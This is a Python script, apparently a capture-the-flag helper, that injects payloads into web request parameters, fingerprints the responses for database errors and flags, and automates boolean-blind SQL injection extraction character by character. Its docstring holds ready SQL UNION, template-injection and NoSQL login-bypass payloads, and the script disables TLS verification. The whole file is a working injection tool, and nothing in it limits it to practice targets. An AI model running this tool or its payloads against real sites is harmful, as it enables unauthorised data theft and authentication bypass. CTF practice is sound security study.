#!/usr/bin/env python3
"""
web-ctf differential-probe & UNION helper.

Sends payloads to a GET/POST parameter and prints a compact fingerprint of each
response (status, length, body-hash, any DB error, and the flag if present) so a
one-byte difference between two inputs is obvious. Also drives boolean-blind
char-by-char extraction.

Examples
--------
# fingerprint a batch of probes (detect SQLi/SSTI/filter behavior)
python3 inject.py -u 'https://t.chals.io/?search=FUZZ' \
    -p "x'"  "x''"  "x"  "{{7*7}}"  "zzz') UnIoN SeLeCt 1,2,3-- -"

# same, POST JSON body (FUZZ placeholder inside the body)
python3 inject.py -u https://t.chals.io/login -m POST \
    --json '{"user":"FUZZ","pass":"x"}' -p '{"$ne":null}'

# boolean-blind extraction: TRUE when the marker string is in the response
python3 inject.py -u 'https://t.chals.io/?id=FUZZ' --blind \
    --true-marker Welcome \
    --template "1 AND substr((SELECT description FROM books WHERE is_secret=1),{i},1)='{c}'"

Notes
-----
- FUZZ in the URL/body is replaced by the (url-encoded, for query) payload.
- Requires only the stdlib. `--insecure` on by default (CTF certs).
"""
import argparse
import hashlib
import re
import sys
import time
import urllib.parse
import urllib.request
import ssl

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

FLAG_RE = re.compile(r'[A-Za-z0-9_]{2,15}\{[^}]{2,}\}')
ERR_RE = re.compile(
    r'(near ".*?": syntax error|SQL syntax|unterminated quoted|'
    r'ORA-\d+|pg_query|sqlite3\.|jinja2\.|freemarker|Traceback|'
    r'Warning:.*|Fatal error:.*)', re.I)


def send(url, method, body_tmpl, json_tmpl, payload, in_query):
    """Return (status, text, elapsed) for one payload."""
    data = None
    headers = {"User-Agent": "web-ctf/inject.py"}
    if in_query:
        u = url.replace("FUZZ", urllib.parse.quote(payload, safe=""))
    else:
        u = url
        if json_tmpl is not None:
            body = json_tmpl.replace("FUZZ", payload.replace('"', '\\"'))
            data = body.encode()
            headers["Content-Type"] = "application/json"
        elif body_tmpl is not None:
            body = body_tmpl.replace("FUZZ", urllib.parse.quote(payload, safe=""))
            data = body.encode()
            headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(u, data=data, method=method, headers=headers)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=15, context=CTX) as r:
            text = r.read().decode("utf-8", "replace")
            code = r.status
    except urllib.error.HTTPError as e:
        text = e.read().decode("utf-8", "replace")
        code = e.code
    except Exception as e:  # noqa: BLE001
        return (-1, f"<error: {e}>", time.time() - t0)
    return (code, text, time.time() - t0)


def fingerprint(code, text, dt):
    h = hashlib.sha1(text.encode(errors="replace")).hexdigest()[:8]
    err = ERR_RE.search(text)
    flag = FLAG_RE.search(text)
    parts = [f"{code}", f"len={len(text):>6}", f"h={h}", f"{dt:.2f}s"]
    if err:
        parts.append(f"ERR[{err.group(0)[:60]}]")
    if flag:
        parts.append(f"FLAG[{flag.group(0)}]")
    return "  ".join(parts)


def run_batch(args):
    in_query = "FUZZ" in args.url and args.json is None and args.body is None
    print(f"[*] {args.method} {args.url}")
    for p in args.payloads:
        code, text, dt = send(args.url, args.method, args.body, args.json, p, in_query)
        print(f"  {fingerprint(code, text, dt):<70}  <= {p!r}")
        m = FLAG_RE.search(text)
        if m:
            print(f"\n[+] FLAG: {m.group(0)}")
            return


def run_blind(args):
    charset = args.charset
    in_query = "FUZZ" in args.url
    out = ""
    i = 1
    print(f"[*] blind extraction, TRUE when {args.true_marker!r} in response")
    while True:
        found = None
        for c in charset:
            payload = args.template.format(i=i, c=c.replace("'", "''"))
            _, text, _ = send(args.url, args.method, args.body, args.json, payload, in_query)
            if args.true_marker in text:
                found = c
                break
        if found is None:
            break
        out += found
        i += 1
        print(f"\r[+] {out}", end="", flush=True)
    print(f"\n[done] {out}")
    m = FLAG_RE.search(out)
    if m:
        print(f"[+] FLAG: {m.group(0)}")


def main():
    ap = argparse.ArgumentParser(description="web-ctf differential probe / blind extractor")
    ap.add_argument("-u", "--url", required=True, help="URL with FUZZ placeholder")
    ap.add_argument("-m", "--method", default="GET")
    ap.add_argument("--body", help="form body template with FUZZ")
    ap.add_argument("--json", help="JSON body template with FUZZ")
    ap.add_argument("-p", "--payloads", nargs="*", default=[], help="payloads to send")
    ap.add_argument("--blind", action="store_true", help="boolean-blind extraction mode")
    ap.add_argument("--template", help="blind payload template with {i} and {c}")
    ap.add_argument("--true-marker", help="substring present only when predicate is TRUE")
    ap.add_argument("--charset",
                    default="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}!@#$%^&*()-+. ")
    args = ap.parse_args()

    if args.blind:
        if not (args.template and args.true_marker):
            ap.error("--blind needs --template and --true-marker")
        run_blind(args)
    else:
        if not args.payloads:
            ap.error("give -p PAYLOAD ... or use --blind")
        run_batch(args)


if __name__ == "__main__":
    main()
